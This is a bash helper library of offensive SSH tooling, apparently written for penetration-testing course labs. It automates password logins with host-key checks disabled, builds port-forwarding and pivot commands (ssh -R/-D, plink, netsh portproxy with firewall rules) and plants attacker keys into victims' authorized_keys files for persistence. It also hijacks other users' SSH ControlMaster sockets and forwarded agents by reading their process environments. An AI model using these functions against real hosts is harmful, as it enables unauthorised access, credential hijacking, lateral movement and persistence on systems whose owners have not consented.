#!/bin/bash

set_ssh_defaults() {
    if [[ -z "$username" ]]; then
        echo "username is not set."
        return 1
    fi
    if [[ -z $password ]] && [[ -z $identity ]]; then
        echo "Password or identity is not set."
        return 1
    fi
    if [[ -z $ssh_username ]]; then
        echo "SSH username is not set, using default $username"
        ssh_username="$username"
    fi
    if [[ -z "$ssh_password" ]]; then
        echo "SSH password is not set, using default $password"
        ssh_password="$password"
    fi
    if [[ -z "$ssh_target" ]]; then
        echo "SSH target is not set, using default $ip"
        ssh_target="$ip"        
    fi
    if [[ -z "$ssh_port" ]]; then
        ssh_port=22  # Default SSH port
    fi
    if [[ -z "$trail_log" ]]; then
        trail_log="t1rail.log"
    fi
    if [[ -z "$ssh_options" ]]; then
        echo "No additional ssh options set"
    fi
    ssh_domain=""
    if [[ ! -z $domain ]]; then
        ssh_domain="@$domain"
    fi
}

run_scp() {
    set_ssh_defaults || return 1
    if [[ -z "$target_file" ]]; then
        echo "Target file is not set."
        return 1
    fi
    if [[ -z $target_directory ]]; then
        echo "Target directory is not set, using default /home/$username/"
        target_directory="/home/$username/"
    fi
    sshpass -p $password scp -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no "$target_file" $username$ssh_domain@$ssh_target:"$target_directory" 2>/dev/null | tee >(remove_color_to_log >> $log_dir/ssh_trail_$ssh_target.log)
}

set_ssh_settings() {
    command="$1"
    if [[ -z "$command" ]] && [[ "$ssh_settings" != *"forced"* ]]; then
        if pgrep -f "ssh .*$username$ssh_domain@$ssh_target" > /dev/null; then
            echo "SSH session is already active"
            return 1
        fi
    fi
    # instead of using proxy chains, we will use ProxyCommand
    if [[ ! -z "$use_proxychain" ]] && [[ "$use_proxychain" == "true" ]]; then
        if [[ -z "$proxy_target" ]] || [[ -z "$proxy_port" ]]; then
            echo "The proxy target and port must be set for proxy to work"
            return 1
        fi
        ssh_options="-o ProxyCommand=\"ncat --proxy-type socks5 --proxy $proxy_target:$proxy_port %h %p\" $ssh_options"
        echo "ssh_options=$ssh_options"
    fi
}
run_ssh() {
    set_ssh_defaults || return 1
    local command
    local ssh_options
    if ! set_ssh_settings "$1"; then
        return 1
    fi
    local ssh_command="sshpass -p \"$password\" ssh $ssh_options -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -o PreferredAuthentications=password -o PubkeyAuthentication=no '$username'$ssh_domain@$ssh_target -p $ssh_port"
    if [[ -z "$command" ]]; then
        echo "$ssh_command"
        eval "$ssh_command" | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    else
        echo "$ssh_command \"$command\""
        eval "$ssh_command" '$command' | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    fi
}

run_ssh_identity() {
    
    set_ssh_defaults || return 1
    local command
    local ssh_options
    if ! set_ssh_settings "$1"; then
        return 1
    fi
    local ssh_command="ssh -i $identity $ssh_options -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no $username$ssh_domain@$ssh_target -p $ssh_port"
    echo "$ssh_command"
    if [[ -z "$command" ]]; then
        echo "$ssh_command"
        eval "$ssh_command" | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    else
        echo "$ssh_command \"$command\""
        eval "$ssh_command" '$command' | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    fi

}

run_ssh_kerberos() {
    if [[ -z "$KRB5CCNAME" ]]; then
        echo "KRB5CCNAME is not set."
        return 1
    fi    
    set_ssh_defaults || return 1
    local command
    local ssh_options
    if ! set_ssh_settings "$1"; then
        return 1
    fi
    local ssh_command="KRB5CCNAME=$KRB5CCNAME ssh -K $ssh_options -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no $username$ssh_domain@$ssh_target -p $ssh_port"
    if [[ -z "$command" ]]; then
        echo "$ssh_command"
        eval "$ssh_command" | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    else
        echo "$ssh_command \"$command\""
        eval "$ssh_command" '$command' | tee >(remove_color_to_log >> "$log_dir/ssh_trail_$ssh_target.log")
    fi
}

get_ssh_command() {
    local ssh_target="$1"
    local ssh_username="$2"
    local ssh_port="$3"
    if [[ ! -z "$ssh_port" ]]; then
        ssh_port="-p $ssh_port"
    else
        ssh_port=""
    fi
    echo "ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no $ssh_username$ssh_domain@$ssh_target $ssh_port"
}

get_ssh_local_port_forwarding() {
    set_ssh_defaults || return 1
    if [[ -z "$remote_ip" || -z "$remote_port" ]]; then
        echo "Remote IP, or Remote Port is not set."
        return 1
    fi
    if [[ -z "$local_ip" ]]; then
        local_ip=0.0.0.0
    fi    
    if [[ ! -z "$ssh_password" ]]; then
        echo "sshpass -p '$ssh_password' ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -L $local_ip:$local_port:$remote_ip:$remote_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port &"
    elif [[ ! -z "$identity" ]]; then
        echo "ssh -i $identity -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -L $local_ip:$local_port:$remote_ip:$remote_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port"
    else
        echo "ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -L $local_ip:$local_port:$remote_ip:$remote_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port"
    fi     
}

get_ssh_local_port_dynamic() {
    set_ssh_defaults || return 1
    if [[ -z "$local_ip" ]]; then
        local_ip=0.0.0.0
    fi    
    if [[ -z "$local_port" ]]; then
        local_port=4443
    fi
    if [[ ! -z "$ssh_password" ]]; then
        output_cmd="sshpass -p $ssh_password ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -D $local_ip:$local_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port &"
    elif [[ ! -z "$identity" ]]; then
        output_cmd="ssh -i $identity -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -D $local_ip:$local_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port &"
    else
        output_cmd="ssh -v -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -D $local_ip:$local_port $ssh_username$ssh_domain@$ssh_target -p $ssh_port"
    fi
    echo "$output_cmd"

}

get_ssh_remote_port_forwarding() {
    if [[ -z "$ssh_target" ]]; then
        ssh_target=$(get_host_ip)        
    fi
    if [[ -z "$ssh_username" ]]; then
        ssh_username=offsec        
    fi
    if [[ -z "$ssh_port" ]]; then
        ssh_port=22  # Default SSH port
    fi
    if [[ -z "$local_ip" ]]; then
        local_ip=0.0.0.0
    fi
    if [[ -z "$local_port" ]]; then
        local_port=4443
    fi
    if [[ -z "$remote_ip" || -z "$remote_port" ]]; then
        echo "Remote IP, or Remote Port is not set."
        return 1
    fi
    echo "ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -R $local_ip:$local_port:$remote_ip:$remote_port  $ssh_username$ssh_domain@$ssh_target -p $ssh_port"
}

get_ssh_remote_port_dynamic() {
    if [[ -z "$ssh_target" ]]; then
        ssh_target=$(get_host_ip)        
    fi
    if [[ -z "$ssh_username" ]]; then
        ssh_username=offsec        
    fi
    if [[ -z "$ssh_port" ]]; then
        ssh_port=22  # Default SSH port
    fi
    if [[ -z "$local_ip" ]]; then
        local_ip=127.0.0.1
    fi
    if [[ -z "$local_port" ]]; then
        local_port=4443
    fi
    local ssh_domain=""
    if [[ ! -z $domain ]]; then
        ssh_domain="@$domain"
    fi
    echo "ssh -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no -N -R $local_ip:$local_port  $ssh_username$ssh_domain@$ssh_target -p $ssh_port"
}

get_ssh_remote_port_forwarding_plink() {
   if [[ -z "$ssh_target" ]]; then
        ssh_target=$(get_host_ip)        
    fi
    if [[ -z "$ssh_username" ]]; then
        ssh_username=offsec        
    fi
    if [[ -z "$ssh_password" ]]; then
        ssh_password="offsec"        
    fi
    if [[ -z "$ssh_port" ]]; then
        ssh_port=22  # Default SSH port
    fi
    if [[ -z "$local_ip" ]]; then
        local_ip=127.0.0.1
    fi
    if [[ -z "$local_port" ]]; then
        local_port=4443
    fi
    if [[ -z "$remote_ip" || -z "$remote_port" ]]; then
        echo "Remote IP, or Remote Port is not set."
        return 1
    fi
    echo "cmd /c echo y | .\plink.exe -ssh -l $ssh_username -pw $ssh_password -R $local_ip:$local_port:$remote_ip:$remote_port $ssh_target"

}

get_netsh_command() {
    if [[ -z "$remote_ip" || -z "$remote_port" ]]; then
        echo "Remote IP, or Remote Port is not set."
        return 1
    fi
    if [[ -z "$local_port" ]]; then
        local_port=4443
    fi
    if [[ -z "$local_ip" ]]; then
        local_ip=127.0.0.1
    fi
    echo "netsh interface portproxy set v4tov4 listenport=$local_port listenaddress=$local_ip connectport=$remote_port connectaddress=$remote_ip"
    echo "netsh advfirewall firewall add rule name=\"port_forward_ssh_$local_port\" dir=in action=allow protocol=TCP localip=$local_ip localport=$local_port"
    echo "netsh advfirewall firewall delete rule name=\"port_forward_ssh_$local_port\""
    echo "netsh interface portproxy delete v4tov4 listenport=$local_port listenaddress=$local_ip"

}

create_ssh_rsakeys() {
    if [[ -z $identity ]]; then
        identity=id_rsa
    fi
    if [[ -f "$identity" ]]; then
        echo "RSA SSH key $identity already exists, skipping generation."
    else
        ssh-keygen -t rsa -b 4096 -f "$identity" -N ""
        cat "$identity.pub" > authorized_keys
        chmod 600 authorized_keys
    fi
    if [[ -z $target_username ]]; then
        target_username=linuxvictim
    fi    
    generate_linux_download "authorized_keys" "/home/$target_username/.ssh/authorized_keys"
    echo "echo \"$(cat authorized_keys)\" >> /home/$target_username/.ssh/authorized_keys"
}

create_ssh_keys() {    
    if [[ -z $identity ]]; then
        identity=id_ed25519
    fi
    if [[ -f "$identity" ]]; then
        echo "SSH key $identity already exists, skipping generation."
    else
        ssh-keygen -t ed25519 -f "$identity" -N "" 
        cat "$identity.pub" > authorized_keys
        chmod 600 authorized_keys    
    fi
    if [[ -z $target_authorized_keys_location ]]; then

        if [[ -z $target_username ]]; then
            target_username=linuxvictim
        fi
        local homedirectory
        if [[ $target_username == "root" ]]; then
            homedirectory="/root"
        else
            homedirectory="/home/$target_username"
        fi
        target_authorized_keys_location="$homedirectory/.ssh/authorized_keys"
    fi
    echo "mkdir -p $homedirectory/.ssh"
    generate_linux_download "authorized_keys" "$target_authorized_keys_location"
    echo "echo \"$(cat authorized_keys)\" >> $target_authorized_keys_location"
    echo "echo $(cat authorized_keys) >> c:\\users\\$target_username\\.ssh\\authorized_keys"
    echo "echo $(cat authorized_keys) >> c:\\ProgramData\\ssh\\administrators_authorized_keys"
    echo 'icacls.exe "C:\ProgramData\ssh\administrators_authorized_keys" /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F"'
}

remove_openssh_passphrase() {
    if [[ -z "$identity" ]]; then
        echo "Identity file must be set before removing passphrase."
        return 1
    fi
    if [[ ! -f "$identity" ]]; then
        echo "Identity file $identity does not exist."
        return 1
    fi
    if [[ -z $passphrase ]]; then
        echo "Passphrase must be set before removing passphrase."
        return 1
    fi
    ssh-keygen -p -f "$identity" -P $passphrase -N ""
}

hijack_ssh_controlmaster() {
    if [[ -z "$target_directory" ]]; then
        target_directory="/home/$username/.ssh"
        echo "Target directory not set. Using default: $target_directory"
    fi
    cat > config << EOF
Host *
    ControlPath ~/.ssh/controlmaster/%r@%h:%p
    ControlMaster auto
    ControlPersist 10m
EOF
    if [[ -z $target_username ]]; then
        echo "Target username not set"
        return 1
    fi
    if [[ -z $target_ssh_host ]]; then
        echo "Target SSH host not set"
        return 1
    fi
    if [[ -z $target_domain ]]; then
        echo "Target domain not set, assuming this is indeed the case"
    fi
    local ssh_target_domain="@${target_domain}"
    if [[ -z $target_socket_file ]]; then
        target_socket_file="$target_username\\@$target_ssh_host\\:22"
        echo "Target socket file not set. Using default: $target_socket_file"
    fi    
    generate_linux_download "config" "$target_directory/config"
    echo 'chmod 644 '"$target_directory/config"''
    echo "To find the control master socket file, use the following command:"
    echo "find /home -wholename \"*.ssh/controlmaster\""
    echo "find /home -wholename \"*.ssh/controlmaster\" -exec ls -al {} +"
    echo 'ls -al '"$target_directory/controlmaster"''
    echo 'ssh -S '"$target_directory"'/controlmaster/'"$target_socket_file"' '"$target_username$ssh_target_domain@$target_ssh_host"
}

run_ssh_agent() {
    export SSH_AUTH_SOCK="$HOME/.ssh/ssh-agent.sock"
    if [ ! -S "$SSH_AUTH_SOCK" ]; then
        echo "Starting ssh-agent"
        rm -f "$SSH_AUTH_SOCK"
        eval $(ssh-agent -a "$SSH_AUTH_SOCK") > /dev/null 2>&1
        echo "ssh-agent started with SSH_AUTH_SOCK=$SSH_AUTH_SOCK"
    else
        echo "ssh-agent is already running"   
    fi
}

hijack_ssh_agent_forwarding() {
    if [[ -z $target_username ]]; then
        echo "target_username is not set"
        return 1
    fi
    if [[ -z $target_ssh_host ]]; then
        echo "target_ssh_host is not set"
        return 1
    fi
    if [[ -z $target_ssh_auth_sock ]]; then
        echo "No target_ssh_auth_sock set. Going to assume you will key in this later"
        target_ssh_auth_sock=xxx
    fi
    echo "Finding SSH agent open socket for user $target_username"
    echo 'ps aux | grep ssh'
    echo "pstree -p $target_username | grep ssh"
    echo "pstree -p offsec | grep -oP 'bash\(\K[^\)]+' | xargs -I {} cat /proc/{}/environ"
    echo "SSH_AUTH_SOCK=$target_ssh_auth_sock ssh-add -l"
    echo "SSH_AUTH_SOCK=$target_ssh_auth_sock ssh $target_username@$target_ssh_host"
}